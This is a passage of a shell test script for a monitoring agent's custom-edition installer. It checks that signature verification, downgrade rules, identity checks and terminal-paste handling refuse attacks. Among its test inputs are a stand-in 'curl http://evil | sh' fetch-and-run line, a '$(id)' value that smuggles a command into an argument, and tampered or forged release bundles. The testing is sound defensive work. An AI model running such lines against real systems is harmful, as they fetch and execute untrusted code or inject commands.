#!/bin/sh
# Enhanced fork: the custom Linux edition's whole lifecycle, end to end, as
# root on a disposable machine (custom-ci only; it installs a service and opens
# test listeners). Throwaway keys only: nothing here can sign a real release.
#
#   test-edition.sh WORK
#
# WORK holds (scripts/custom-linux/ci-build.sh):
#   v1/ v2/      test-key builds reporting 1.3.0.N and 1.3.0.N+1 (the binary only)
#   prod         a production-key build (custom/keys/release.keys)
#   official     the official agent binary
#   install.sh   the hub's installer (the official one)
#   legacy-install-custom.sh   the installer published with custom-linux-v1.3.0.1
#   key.pem pub.pem other.pem otherpub.pem   two throwaway Ed25519 key pairs
#
# The installs go the way the panel's commands send them: the owner's
# bootstrap (scripts/custom-linux/bootstrap.sh, here holding the throwaway
# key) with the line the 「Linux 增强版」 tab shows, the official install.sh for
# the 「Linux」 tab, and the kept installer's --upgrade for the update page.
# A local file server stands in for the hub's relay. Every refusal must leave
# the machine byte-identical and the agent running.
set -eu
W=$(cd "$1" && pwd)
HERE=$(cd "$(dirname "$0")" && pwd)
ARCH=$(uname -m)
[ "$ARCH" = arm64 ] && ARCH=aarch64
NAME=monitor-agent-custom
BIN=/opt/monitor/monitor-agent
ENVF=/opt/monitor/agent.env
KEEP=/opt/monitor/custom
EDITION=custom-linux-test
COMMIT=0123456789abcdef0123456789abcdef01234567
PORT=${TEST_PORT:-18733}
HUB=http://127.0.0.1:$PORT
TOK=$(printf 'a%.0s' $(seq 64))
TOK2=$(printf 'b%.0s' $(seq 64))
export MONITOR_CONNECT_WAIT=4
if [ -d /run/systemd/system ]; then INIT=systemd; SVC=/etc/systemd/system/monitor-agent.service; else INIT=openrc; SVC=/etc/init.d/monitor-agent; fi
STEPS=0
pass() { STEPS=$((STEPS + 1)); echo "PASS  $*"; }
fail() {
	echo "FAIL  $*" >&2
	[ ! -f "$W/out" ] || { echo "--- last output" >&2; tail -n 20 "$W/out" >&2; }
	exit 1
}
running() {
	if [ "$INIT" = systemd ]; then systemctl is-active --quiet monitor-agent; else pidof monitor-agent >/dev/null; fi
}
# Changes whenever the agent process is restarted.
started() {
	if [ "$INIT" = systemd ]; then systemctl show -p ActiveEnterTimestampMonotonic --value monitor-agent; else pidof monitor-agent; fi
}
version_is() {
	got=$("$BIN" version 2>/dev/null | sed -n 's/^monitor-agent \([0-9.]*\) (\([a-z-]*\) .*/\1 \2/p')
	[ "$got" = "$1" ] || fail "installed is '$got', expected '$1'"
}
official_is_installed() {
	"$BIN" version >/dev/null 2>&1 && fail "a custom binary is installed, expected the official one"
	cmp -s "$BIN" "$W/official" || fail "the binary is not the official one"
	return 0
}
exposure_is() {
	if grep -qx 'MONITOR_EXPOSURE=1' "$ENVF"; then e=on; else e=off; fi
	[ "$e" = "$1" ] || fail "exposure is $e, expected $1"
	[ "$(stat -c %a "$ENVF")" = 600 ] || fail "env file mode $(stat -c %a "$ENVF")"
}
token_is() { [ "$(sed -n 's/^MONITOR_TOKEN=//p' "$ENVF")" = "$1" ] || fail "token changed"; }
state() { cat "$BIN" "$ENVF" "$SVC" 2>/dev/null | sha256sum | cut -d' ' -f1; }
# The env file without the exposure line, which is the one line an edition
# switch may change.
env_core() { grep -v '^MONITOR_EXPOSURE=' "$ENVF" | sha256sum | cut -d' ' -f1; }

V1=$("$W/v1/$NAME-$ARCH-unknown-linux-musl" version | sed -n 's/^monitor-agent \([0-9.]*\) .*/\1/p')
V2=$("$W/v2/$NAME-$ARCH-unknown-linux-musl" version | sed -n 's/^monitor-agent \([0-9.]*\) .*/\1/p')

# bundle DIR FROM [edition] [key] [arch-claimed] [key-claimed] [installer]: a
# release as custom-linux-build makes it, signed as the owner would, of the
# binary in W/FROM. The manifest names the signing key unless another is
# claimed.
bundle() {
	d=$W/$1
	rm -rf "$d"
	mkdir -p "$d"
	arch=${5:-$ARCH}
	cp "$W/$2/$NAME-$ARCH-unknown-linux-musl" "$d/$NAME-$arch-unknown-linux-musl"
	sed "s/^EDITION_EXPECTED=.*/EDITION_EXPECTED=\"$EDITION\"/" "${7:-$HERE/install-custom.sh}" >"$d/install-custom.sh"
	version=$("$W/$2/$NAME-$ARCH-unknown-linux-musl" version | sed -n 's/^monitor-agent \([0-9.]*\) .*/\1/p')
	key=${4:-key}
	pubkey=pub
	[ "$key" = key ] || pubkey=otherpub
	[ -z "${6:-}" ] || pubkey=$6
	"$HERE/release.sh" manifest "$d" "$arch" "$version" "$COMMIT" 2026-12-08T00:00:00Z \
		"$("$HERE/release.sh" key-id "$W/$pubkey.pem")" "${3:-$EDITION}"
	openssl pkeyutl -sign -inkey "$W/$key.pem" -rawin -in "$d/$NAME-$arch.manifest" -out "$d/$NAME-$arch.manifest.sig"
}
sign() { openssl pkeyutl -sign -inkey "$W/key.pem" -rawin -in "$1/$NAME-$ARCH.manifest" -out "$1/$NAME-$ARCH.manifest.sig"; }

# The hub's relay: /agent/custom/ serves the bundle named.
mkdir -p "$W/www/agent"
relay() { ln -sfn "$W/$1" "$W/www/agent/custom"; }
python3 -m http.server --bind 127.0.0.1 "$PORT" --directory "$W/www" >/dev/null 2>&1 &
SERVER_PID=$!
trap 'kill $SERVER_PID 2>/dev/null || true' EXIT
sleep 1

# The owner's bootstrap, holding the throwaway key instead of the production
# keys, and expecting the test edition.
PUBLINE="$("$HERE/release.sh" key-id "$W/pub.pem") $("$HERE/release.sh" fingerprint "$W/pub.pem") $(grep -v -- ----- "$W/pub.pem" | tr -d '\n')"
mkboot() { # mkboot FILE KEYLINE
	sed '1d;$d' "$HERE/bootstrap.sh" | awk -v k="$2" -v ed="$EDITION" '
		/^KEYS=/ { print "KEYS=\x27"; print k; print "\x27"; skip = 1; next }
		skip && /^\x27$/ { skip = 0; next }
		skip { next }
		/^EDITION=/ { print "EDITION=" ed; next }
		{ print }' >"$1"
}
mkboot "$W/boot.sh" "$PUBLINE"
grep -q "$(echo "$PUBLINE" | cut -c1-16)" "$W/boot.sh" || fail "test bootstrap not built"
# boot LINE...: what running the saved snippet and pasting the panel's line does.
boot() { sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK $*"; }

# expect CODE DESCRIPTION COMMAND…
expect() {
	want=$1 what=$2
	shift 2
	rc=0
	"$@" >"$W/out" 2>&1 || rc=$?
	[ "$rc" = "$want" ] || { cat "$W/out"; fail "$what: exit $rc, expected $want"; }
}
# refused DESCRIPTION COMMAND…: must fail, and change nothing at all.
refused() {
	what=$1
	shift
	before=$(state)
	was=$(started)
	if "$@" >"$W/out" 2>&1; then
		cat "$W/out"
		fail "accepted: $what"
	fi
	[ "$(state)" = "$before" ] || fail "the machine changed after refusing: $what"
	running || fail "agent not running after refusing: $what"
	[ "$(started)" = "$was" ] || fail "the agent was restarted although refused: $what"
	pass "refused: $what -- $(grep -v '^$' "$W/out" | tail -n 1)"
}

bundle good1 v1
bundle good2 v2
# The attack bundles carry the version the line asks for (V2), so each is
# refused by the check it names, not by the version check before it.
bundle wrongkey v2 "$EDITION" other
bundle prodedition v2 custom-linux
other_arch=x86_64
[ "$ARCH" = x86_64 ] && other_arch=aarch64
bundle wrongarch v2 "$EDITION" key "$other_arch"
# Named for this machine, but the manifest inside says the other architecture.
bundle otherarch v2 "$EDITION" key "$other_arch"
for f in "$NAME-$other_arch.manifest" "$NAME-$other_arch.manifest.sig" "$NAME-$other_arch-unknown-linux-musl"; do
	mv "$W/otherarch/$f" "$W/otherarch/$(echo "$f" | sed "s/$other_arch/$ARCH/")"
done
bundle forged v2 "$EDITION" other "" pub
bundle tampered v2
printf 'x' >>"$W/tampered/$NAME-$ARCH-unknown-linux-musl"
bundle badinstaller v2
echo 'echo pwned' >>"$W/badinstaller/install-custom.sh"
# Signed, but its embedded official installer is not the reviewed one.
bundle badofficial v2
sed -i 's/^# Installs monitor-agent as a systemd or OpenRC service.$/# altered/' "$W/badofficial/install-custom.sh"
"$HERE/release.sh" manifest "$W/badofficial" "$ARCH" "$V2" "$COMMIT" 2026-12-08T00:00:00Z \
	"$("$HERE/release.sh" key-id "$W/pub.pem")" "$EDITION"
sign "$W/badofficial"
bundle truncated v2
head -c 100000 "$W/good2/$NAME-$ARCH-unknown-linux-musl" >"$W/truncated/$NAME-$ARCH-unknown-linux-musl"
# The release the official 1.3.0.1 installer shipped with, for the migration.
bundle legacy1 v1 "$EDITION" key "" "" "$W/legacy-install-custom.sh"

# ==== 1. fresh custom install, one command ====
[ ! -e "$BIN" ] || fail "the machine is not clean"
relay good1
expect 3 "fresh install (no hub answers here, so the connection stays unconfirmed)" boot source=hub version="$V1"
version_is "$V1 $EDITION"
exposure_is on
token_is "$TOK"
grep -q "^MONITOR_SERVER=$HUB\$" "$ENVF" || fail "server not recorded"
running || fail "not running"
uid=$(awk '/^Uid:/ { print $2 }' "/proc/$(pidof monitor-agent | cut -d' ' -f1)/status")
[ "$uid" = "$(id -u monitor-agent)" ] || fail "the agent runs as uid $uid"
[ "$(sed -n 's/^version //p' "$KEEP/current/$NAME-$ARCH.manifest")" = "$V1" ] || fail "release not kept"
grep -q 'connection to the hub was not seen' "$W/out" || fail "no unconfirmed-connection notice"
# The closing status shows the machine as it is after the install, not before.
grep -qx "agent:    $V1 ($EDITION)" "$W/out" || fail "the closing status does not show the installed $V1"
grep -qx 'exposure: on' "$W/out" || fail "the closing status does not show exposure on"
pass "fresh install of $V1 through the bootstrap and the embedded official installer; exposure on; runs as monitor-agent; connection reported unconfirmed, not rolled back"
UNIT_CUSTOM=$(sha256sum "$SVC" | cut -d' ' -f1)

# ==== 2. the same command again: nothing to do ====
before=$(state)
was=$(started)
expect 0 "repeated install" boot source=hub version="$V1"
grep -q 'nothing to do' "$W/out" || fail "repeat did not report nothing to do"
[ "$(state)" = "$before" ] && [ "$(started)" = "$was" ] || fail "a repeated install changed or restarted something"
pass "repeated install: nothing changed, no restart"
expect 0 "dry run" boot source=hub version="$V1" dry-run
pass "dry run of the same: nothing to do"

# ==== 2b. the official sandbox is required, as the official installer writes it ====
# The capability test, on crafted /proc/1/status contents.
sed -n '/^systemd_has_cap_sys_admin() {/,/^}/p' "$KEEP/current/install-custom.sh" |
	sed "s#/proc/1/status#$W/p1status#" >"$W/capfn.sh"
grep -q "$W/p1status" "$W/capfn.sh" || fail "systemd_has_cap_sys_admin not found in the installer"
. "$W/capfn.sh"
cap_case() { # cap_case WANT CAPBND CAPEFF
	printf 'Name:\tsystemd\nCapEff:\t%s\nCapBnd:\t%s\n' "$3" "$2" >"$W/p1status"
	if systemd_has_cap_sys_admin; then got=yes; else got=no; fi
	[ "$got" = "$1" ] || fail "CAP_SYS_ADMIN test: CapBnd $2 CapEff $3 gave $got"
}
cap_case yes 000001ffffffffff 000001ffffffffff
cap_case yes 200000 200000
cap_case no 000001ffffdfffff 000001ffffffffff
cap_case no 000001ffffffffff 0000000000000000
cap_case no 000001ffffffffff zz
cap_case no 000001ffffffffff 00000000000000000
rm -f "$W/p1status"
systemd_has_cap_sys_admin && fail "an unreadable status counts as CAP_SYS_ADMIN"
pass "CAP_SYS_ADMIN test: bounding and effective sets, bit 21, malformed and unreadable status"
if [ "$INIT" = systemd ]; then
	cp -p "$SVC" "$W/unit.saved"
	sed -i '/^NoNewPrivileges=yes$/d' "$SVC"
	refused "a unit without NoNewPrivileges=" boot source=hub version="$V1"
	cp -p "$W/unit.saved" "$SVC"
	sed -i '/^PrivateDevices=yes$/d' "$SVC"
	sed -i "s#$W/p1status#/proc/1/status#" "$W/capfn.sh"
	. "$W/capfn.sh"
	if systemd_has_cap_sys_admin; then
		refused "a unit without PrivateDevices= where systemd holds CAP_SYS_ADMIN" boot source=hub version="$V1"
	else
		expect 0 "a unit without PrivateDevices= where systemd lacks CAP_SYS_ADMIN" boot source=hub version="$V1"
		pass "without CAP_SYS_ADMIN for systemd, a unit without PrivateDevices= (as the official installer writes it there) is accepted"
	fi
	cp -p "$W/unit.saved" "$SVC"
fi

# ==== 3. custom -> official through the 「Linux」 tab's command ====
CORE=$(env_core)
sh "$W/install.sh" --server "$HUB" --token "$TOK" --binary "$W/official" >"$W/out" 2>&1 || fail "official reinstall"
official_is_installed
running || fail "official not running"
grep -q '^MONITOR_EXPOSURE=' "$ENVF" && fail "exposure line survived the switch to the official agent"
token_is "$TOK"
[ "$(env_core)" = "$CORE" ] || fail "configuration changed beyond the exposure line"
pass "custom -> official with the official installer: exposure off, token and configuration kept"
UNIT_OFFICIAL=$(sha256sum "$SVC" | cut -d' ' -f1)
[ "$UNIT_OFFICIAL" = "$UNIT_CUSTOM" ] || fail "the two installs wrote different service definitions"

# ==== 4. the update commands never switch editions ====
refused "custom update command on the official agent" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V1"
grep -q 'never switches editions' "$W/out" || fail "no pointer to the installation command"

# ==== 5. official -> custom through the bootstrap: same node, exposure on ====
expect 3 "official -> custom" boot source=hub version="$V1"
version_is "$V1 $EDITION"
exposure_is on
token_is "$TOK"
[ "$(env_core)" = "$CORE" ] || fail "configuration changed beyond the exposure line"
[ "$(sha256sum "$SVC" | cut -d' ' -f1)" = "$UNIT_OFFICIAL" ] || fail "the service definition changed"
pass "official -> custom: binary replaced, exposure on, token, configuration and service definition unchanged"

# ==== 6. repeated switching, both ways ====
for round in 1 2; do
	sh "$W/install.sh" --server "$HUB" --token "$TOK" --binary "$W/official" >"$W/out" 2>&1 || fail "round $round to official"
	official_is_installed
	expect 3 "round $round to custom" boot source=hub version="$V1"
	version_is "$V1 $EDITION"
	exposure_is on
	token_is "$TOK"
done
pass "switched official <-> custom twice more; identity kept each time"

# ==== 7. exposure off survives upgrades ====
sh "$KEEP/current/install-custom.sh" --exposure off >"$W/out" 2>&1 || fail "exposure off"
exposure_is off
relay good2
expect 0 "upgrade dry run" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2" --dry-run
version_is "$V1 $EDITION"
expect 3 "upgrade from the relay" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"
version_is "$V2 $EDITION"
exposure_is off
ls -d /opt/monitor/.custom-dl-* >/dev/null 2>&1 && fail "the download directory was left behind"
pass "update command: $V1 -> $V2 verified by the installed agent; exposure stays off"
before=$(state)
was=$(started)
expect 0 "update when up to date" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"
grep -q 'nothing to do' "$W/out" || fail "no nothing-to-do"
[ "$(state)" = "$before" ] && [ "$(started)" = "$was" ] || fail "an up-to-date update restarted or changed something"
pass "update command when up to date: exit 0, no restart"
expect 0 "reinstall through the bootstrap" boot source=hub version="$V2"
exposure_is off
pass "reinstall through the installation command keeps exposure off"

# ==== 8. exposure on survives rollback and upgrade ====
sh "$KEEP/current/install-custom.sh" --exposure on >"$W/out" 2>&1 || fail "exposure on"
expect 3 "rollback" sh "$KEEP/current/install-custom.sh" --rollback
version_is "$V1 $EDITION"
exposure_is on
expect 3 "second rollback" sh "$KEEP/current/install-custom.sh" --rollback
version_is "$V2 $EDITION"
exposure_is on
pass "rollback and back, verified again each time; exposure stays on"

# ==== 9. downgrades are refused ====
relay good1
refused "update command offering an older release" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V1"
refused "installation command offering an older release" boot source=hub version="$V1"
refused "update asking for a version the source does not offer" sh "$KEEP/current/install-custom.sh" --upgrade --from hub --version "$V2"

# ==== 10. identity conflicts ====
relay good2
refused "another node's token, not confirmed" sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK2 source=hub version=$V2"
refused "another hub" sh "$W/boot.sh" "monitor-enhanced server=http://localhost:$PORT token=$TOK source=hub version=$V2"
grep -q 'reports to' "$W/out" || fail "the other hub was not named"
expect 3 "another token, confirmed" sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK2 source=hub version=$V2 replace-token"
token_is "$TOK2"
exposure_is on
expect 3 "back to the first token" sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK source=hub version=$V2 replace-token interval=5"
token_is "$TOK"
grep -q -- '--interval 5' "$SVC" || fail "interval not applied"
exposure_is on
pass "a reissued token and a new interval are applied only when given and confirmed; exposure kept"

# ==== 11. what a compromised source or bootstrap cannot do ====
for case in "wrongkey:signed by a key the bootstrap does not hold" \
	"forged:naming the trusted key, signed by another" \
	"otherarch:this machine's file names around another architecture's manifest" \
	"tampered:binary altered after signing" \
	"badinstaller:installer altered after signing" \
	"wrongarch:manifest for another architecture" \
	"prodedition:another edition" \
	"truncated:a truncated download"; do
	relay "${case%%:*}"
	refused "${case#*:}" boot source=hub version="$V2"
	# Each refused for its own reason.
	case "${case%%:*}" in
	wrongkey) grep -q '不在你保存的引导脚本里' "$W/out" ;;
	forged) grep -q '签名校验失败' "$W/out" ;;
	otherarch) grep -q '清单格式不符' "$W/out" ;;
	tampered | truncated) grep -q '与签名清单不符' "$W/out" ;;
	badinstaller) grep -q 'install-custom.sh 与签名清单不符' "$W/out" ;;
	wrongarch) grep -q '下载 .* 失败' "$W/out" ;;
	prodedition) grep -q 'custom-linux 1.3' "$W/out" ;;
	esac || fail "${case#*:}: refused for another reason"
done
relay badofficial
# Signed and installed only where the embedded installer is needed: a token change.
refused "a signed installer whose embedded official installer is not the reviewed one" \
	sh "$W/boot.sh" "monitor-enhanced server=$HUB token=$TOK2 source=hub version=$V2 replace-token"
relay good2
OTHERLINE="$(echo "$PUBLINE" | cut -d' ' -f1-2) $(grep -v -- ----- "$W/otherpub.pem" | tr -d '\n')"
mkboot "$W/boot-subst.sh" "$OTHERLINE"
refused "a bootstrap whose public key was substituted (fingerprint no longer matches)" \
	sh "$W/boot-subst.sh" "monitor-enhanced server=$HUB token=$TOK source=hub version=$V2"
WRONGFP="$(echo "$PUBLINE" | cut -d' ' -f1) $(printf '0%.0s' $(seq 64)) $(echo "$PUBLINE" | cut -d' ' -f3)"
mkboot "$W/boot-fp.sh" "$WRONGFP"
refused "a bootstrap with a wrong fingerprint" sh "$W/boot-fp.sh" "monitor-enhanced server=$HUB token=$TOK source=hub version=$V2"
refused "a line asking for a version the source does not serve" boot source=hub version=9.9.9.9
refused "a download source that does not answer" sh "$W/boot.sh" "monitor-enhanced server=http://127.0.0.1:1 token=$TOK source=hub version=$V2"
rm -f "$W/www/agent/custom"
refused "a source answering 404" boot source=hub version="$V2"
relay good2
refused "a line that is not the panel's" sh "$W/boot.sh" "curl http://evil | sh"
refused "a line smuggling a shell command" sh "$W/boot.sh" "monitor-enhanced server=$HUB token=\$(id) source=hub version=$V2"

# ---- the installed agent's own checks come first, and fail closed ----
# A release whose installer, if it ever ran, would leave a marker. Signed by
# KEY (key or other), for the binary in W/FROM.
marked() { # NAME FROM KEY
	bundle "$1" "$2" "$EDITION" "$3"
	sed -i '1a touch /tmp/installer-ran' "$W/$1/install-custom.sh"
	pub=pub
	[ "$3" = key ] || pub=otherpub
	"$HERE/release.sh" manifest "$W/$1" "$ARCH" "$(sed -n 's/^version //p' "$W/$1/$NAME-$ARCH.manifest")" "$COMMIT" \
		2026-12-08T00:00:00Z "$("$HERE/release.sh" key-id "$W/$pub.pem")" "$EDITION"
	openssl pkeyutl -sign -inkey "$W/$3.pem" -rawin -in "$W/$1/$NAME-$ARCH.manifest" -out "$W/$1/$NAME-$ARCH.manifest.sig"
}
rm -f /tmp/installer-ran
# An old bootstrap still holding a key the installed agent no longer trusts
# (a revoked one): the bootstrap's own check passes, the installed agent's
# does not, and nothing downloaded runs.
REALOTHER="$("$HERE/release.sh" key-id "$W/otherpub.pem") $("$HERE/release.sh" fingerprint "$W/otherpub.pem") $(grep -v -- ----- "$W/otherpub.pem" | tr -d '\n')"
mkboot "$W/boot-old.sh" "$PUBLINE\\n$REALOTHER"
marked revoked v2 other
relay revoked
refused "a release signed by a key an old bootstrap holds but the installed agent does not trust" \
	sh "$W/boot-old.sh" "monitor-enhanced server=$HUB token=$TOK source=hub version=$V2"
grep -q '本机已安装的增强版 agent 拒绝' "$W/out" || fail "not refused by the installed agent"
[ ! -e /tmp/installer-ran ] || fail "the downloaded installer ran before the installed agent's check"
# An older release, validly signed: the installed agent's downgrade rule.
marked older v1 key
relay older
refused "an older signed release offered by the installation line (installed agent's downgrade rule)" \
	boot source=hub version="$V1"
grep -q '本机已安装的增强版 agent 拒绝' "$W/out" || fail "not refused by the installed agent"
[ ! -e /tmp/installer-ran ] || fail "the downloaded installer ran before the installed agent's check"
pass "the installed agent verifies before anything downloaded runs: a key it no longer trusts and an older release are refused, the downloaded installer never ran"
# Exactly one binary entry and one installer entry.
bundle dupfile v2
sed -i '7d' "$W/dupfile/$NAME-$ARCH.manifest"
sed -i "6p" "$W/dupfile/$NAME-$ARCH.manifest"
sign "$W/dupfile"
[ "$(grep -c "^file $NAME-$ARCH-unknown-linux-musl " "$W/dupfile/$NAME-$ARCH.manifest")" = 2 ] || fail "dupfile not built"
bundle extraline v2
sed -i "7a file extra 1 $(printf '0%.0s' $(seq 64))" "$W/extraline/$NAME-$ARCH.manifest"
sign "$W/extraline"
for case in "dupfile:a signed manifest naming the binary twice and no installer" \
	"extraline:a signed manifest with an extra file entry"; do
	relay "${case%%:*}"
	refused "${case#*:}" boot source=hub version="$V2"
	grep -q '清单格式不符' "$W/out" || fail "${case#*:}: refused for another reason"
done
relay good2
# Direct installer use without an anchor where one is needed.
sh "$W/install.sh" --server "$HUB" --token "$TOK" --binary "$W/official" >/dev/null 2>&1 || fail "back to official"
refused "the installer run on the official agent without --first-install" sh "$W/good2/install-custom.sh"
refused "first install with a key but no recorded fingerprint" sh "$W/good2/install-custom.sh" --first-install --trust-key "$W/pub.pem"
refused "first install with the substituted key and its own fingerprint" \
	sh "$W/good2/install-custom.sh" --first-install --trust-key "$W/otherpub.pem" --fingerprint "$("$HERE/release.sh" fingerprint "$W/otherpub.pem")"
refused "first install with a wrong manifest hash" sh "$W/good2/install-custom.sh" --first-install --manifest-sha256 "$(printf '0%.0s' $(seq 64))"
FP=$("$HERE/release.sh" fingerprint "$W/pub.pem")
refused "first install, a signed manifest naming the binary twice" \
	sh "$W/dupfile/install-custom.sh" --first-install --trust-key "$W/pub.pem" --fingerprint "$FP"
refused "first install, a signed manifest with an extra file entry" \
	sh "$W/extraline/install-custom.sh" --first-install --trust-key "$W/pub.pem" --fingerprint "$FP"

# ==== 11b. the real terminal: the saved snippet pasted into a root shell ====
# A pseudo-terminal stands in for Termius: the snippet is pasted as saved
# (here-document and all), then what the clipboard holds at the prompt.
# Nothing after the line may reach the root shell while the bootstrap runs,
# a pasted "yes" must not answer its question, and Ctrl-C or termination must
# leave no token directory and the terminal's settings as they were.
SHELL_I=bash
command -v bash >/dev/null 2>&1 || SHELL_I="sh"
{ echo "sh -s <<'MONITOR_ENHANCED'"; cat "$W/boot.sh"; echo "MONITOR_ENHANCED"; } >"$W/snippet.txt"
cat >"$W/term.py" <<'EOF'
import os, pty, select, signal, sys, time
shell, snippet, actions = sys.argv[1], open(sys.argv[2]).read(), sys.argv[3:]
pid, fd = pty.fork()
if pid == 0:
    os.environ["PS1"] = "READY# "
    os.execvp(shell, [shell, "-i"] if shell != "bash" else ["bash", "--norc", "--noprofile", "-i"])
out = b""
def pump(pat=None, t=60.0):
    global out
    start, end = len(out), time.time() + t
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 0.1)
        if r:
            try: b = os.read(fd, 4096)
            except OSError: return False
            out += b
            if pat and pat.encode() in out[start:]: return True
    return pat is None
def bootstrap_pid():
    for p in os.listdir("/proc"):
        if p.isdigit():
            try:
                if open(f"/proc/{p}/cmdline", "rb").read() == b"sh\0-s\0": return int(p)
            except OSError: pass
pump("READY# ", 10)
os.write(fd, b"stty -g >/tmp/tty-before\n"); pump("READY# ", 10)
# The prompt as printed at run time (followed by CR LF), not its text echoed
# while the snippet itself is being pasted.
os.write(fd, snippet.encode()); pump("回车：\r\n", 60)
for a in actions:
    k, _, v = a.partition(":")
    if k == "paste": os.write(fd, v.replace("\\n", "\n").encode())
    elif k == "sleep": pump(None, float(v))
    elif k == "ctrlc": os.write(fd, b"\x03")
    elif k == "term":
        p = bootstrap_pid()
        if p: os.killpg(os.getpgid(p), signal.SIGTERM)
pump("READY# ", 240)
time.sleep(0.5)
os.write(fd, b"stty -g >/tmp/tty-after\n"); pump("READY# ", 10)
os.write(fd, b"exit\n"); pump(None, 2)
sys.stdout.write(out.decode(errors="replace"))
EOF
# term NAME ACTION…: the scenario's screen in W/term-NAME.txt; then the checks
# every scenario shares.
term() {
	name=$1
	shift
	rm -f /tmp/tty-before /tmp/tty-after /tmp/pasted-ran
	touch "$W/term-stamp"
	python3 "$W/term.py" "$SHELL_I" "$W/snippet.txt" "$@" >"$W/term-$name.txt" 2>&1 || true
	cp "$W/term-$name.txt" "$W/out"
	[ -s /tmp/tty-before ] && cmp -s /tmp/tty-before /tmp/tty-after || fail "$name: terminal settings not restored"
	[ ! -e /tmp/pasted-ran ] || fail "$name: pasted content ran in the root shell"
	[ -z "$(find /tmp -maxdepth 1 -type d -name 'tmp.*' -newer "$W/term-stamp" 2>/dev/null)" ] || fail "$name: a bootstrap directory was left"
	! grep -rqs "$TOK" /tmp/tmp.* 2>/dev/null || fail "$name: the token was left in /tmp"
}
LINE="monitor-enhanced server=$HUB token=$TOK source=hub version=$V2"
relay good2
term multiline "paste:$LINE\\ntouch /tmp/pasted-ran\\necho pasted >>/tmp/pasted-ran\\n"
grep -q '丢弃了参数之后粘贴或输入的' "$W/out" || fail "multiline: nothing reported as discarded"
version_is "$V2 $EDITION"
pass "a multi-line paste: the line is used, the rest discarded and never run by the root shell; terminal restored; no token left"
sh "$W/install.sh" --server "$HUB" --token "$TOK" --binary "$W/official" >/dev/null 2>&1 || fail "back to official"
term delayed "paste:$LINE\\n" "sleep:1.5" "paste:touch /tmp/pasted-ran\\n"
grep -q '丢弃了参数之后粘贴或输入的' "$W/out" || fail "delayed: nothing reported as discarded"
version_is "$V2 $EDITION"
pass "input arriving 1.5 s later, while the install runs, is discarded at exit, not run; terminal restored"
sh "$W/install.sh" --server "$HUB" --token "$TOK" --binary "$W/official" >/dev/null 2>&1 || fail "back to official"
before=$(state)
term yes "paste:monitor-enhanced server=$HUB token=$TOK2 source=hub version=$V2\\nyes\\n" "sleep:1.5" "paste:no\\n"
grep -q '已取消' "$W/out" || fail "yes: the pasted yes answered the question"
[ "$(state)" = "$before" ] || fail "yes: the machine changed"
pass "a pasted 'yes' after the line does not answer the token question; it is discarded first"
# A source that accepts connections and never answers: the download hangs.
python3 -c 'import socket, sys, time
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1); s.bind(("127.0.0.1", int(sys.argv[1]))); s.listen(16); time.sleep(600)' $((PORT + 3)) &
HANG=$!
sleep 0.5
HANGLINE="monitor-enhanced server=http://127.0.0.1:$((PORT + 3)) token=$TOK source=hub version=$V2"
before=$(state)
term ctrlc "paste:$HANGLINE\\n" "sleep:2" "ctrlc"
[ "$(state)" = "$before" ] && running || fail "ctrlc: the machine changed"
pass "Ctrl-C during the download: bootstrap directory and token removed, terminal restored, nothing changed"
term sigterm "paste:$HANGLINE\\n" "sleep:2" "term"
[ "$(state)" = "$before" ] && running || fail "sigterm: the machine changed"
pass "SIGTERM during the download: bootstrap directory and token removed, terminal restored, nothing changed"
kill "$HANG" 2>/dev/null || true

# ==== 12. migration from the 1.3.0.1 installer ====
sh "$W/legacy1/install-custom.sh" --first-install --trust-key "$W/pub.pem" \
	--fingerprint "$("$HERE/release.sh" fingerprint "$W/pub.pem")" --exposure on >"$W/out" 2>&1 || fail "legacy install"
version_is "$V1 $EDITION"
exposure_is on
relay good2
expect 3 "upgrade of a node installed by the 1.3.0.1 installer, through the installation command" boot source=hub version="$V2"
version_is "$V2 $EDITION"
exposure_is on
[ "$(sed -n 's/^version //p' "$KEEP/previous/$NAME-$ARCH.manifest")" = "$V1" ] || fail "the legacy release is not kept for rollback"
pass "node installed with the 1.3.0.1 installer: upgraded with the installation command, exposure kept, legacy release kept for rollback"

# ==== 13. one run at a time; interrupted runs ====
sleep 30 &
HOLDER=$!
mkdir /run/monitor-agent-custom.lock 2>/dev/null || mkdir /opt/monitor/.custom-lock
L=/run/monitor-agent-custom.lock
[ -d "$L" ] || L=/opt/monitor/.custom-lock
echo "$HOLDER" >"$L/pid"
refused "a second run while one holds the lock" sh "$KEEP/current/install-custom.sh" --exposure off
kill "$HOLDER" 2>/dev/null || true
wait "$HOLDER" 2>/dev/null || true
expect 0 "a lock left by a run that is gone" sh "$KEEP/current/install-custom.sh" --exposure on
grep -q 'took over the lock' "$W/out" || fail "stale lock not reported"
pass "a stale lock is taken over"
# A run killed after stopping the agent and replacing the binary.
TXN=/opt/monitor/.custom-txn
mkdir -m 0700 "$TXN"
echo swap >"$TXN/phase"
cp -p "$BIN" "$TXN/bin"
cp -p "$ENVF" "$TXN/env"
if [ "$INIT" = systemd ]; then cp -p "$SVC" "$TXN/unit"; else cp -p "$SVC" "$TXN/rc"; fi
GOOD=$(state)
if [ "$INIT" = systemd ]; then systemctl stop monitor-agent; else rc-service monitor-agent stop >/dev/null; fi
cp "$W/official" "$BIN"
echo 'MONITOR_EXPOSURE=1' >>"$ENVF"
expect 0 "the next run after an interrupted one" sh "$KEEP/current/install-custom.sh" --status
expect 0 "a run after an interrupted one" sh "$KEEP/current/install-custom.sh" --exposure on
grep -q 'interrupted run left this machine mid-change' "$W/out" || fail "no recovery reported"
[ ! -d "$TXN" ] || fail "transaction left behind"
version_is "$V2 $EDITION"
running || fail "not running after recovery"
[ "$(state)" = "$GOOD" ] || fail "recovery did not restore the previous state"
pass "a run interrupted mid-change is undone by the next run"
mkdir "$KEEP/.new"
cp "$KEEP/current/"* "$KEEP/.new/"
mv "$KEEP/current" "$KEEP/.prev"
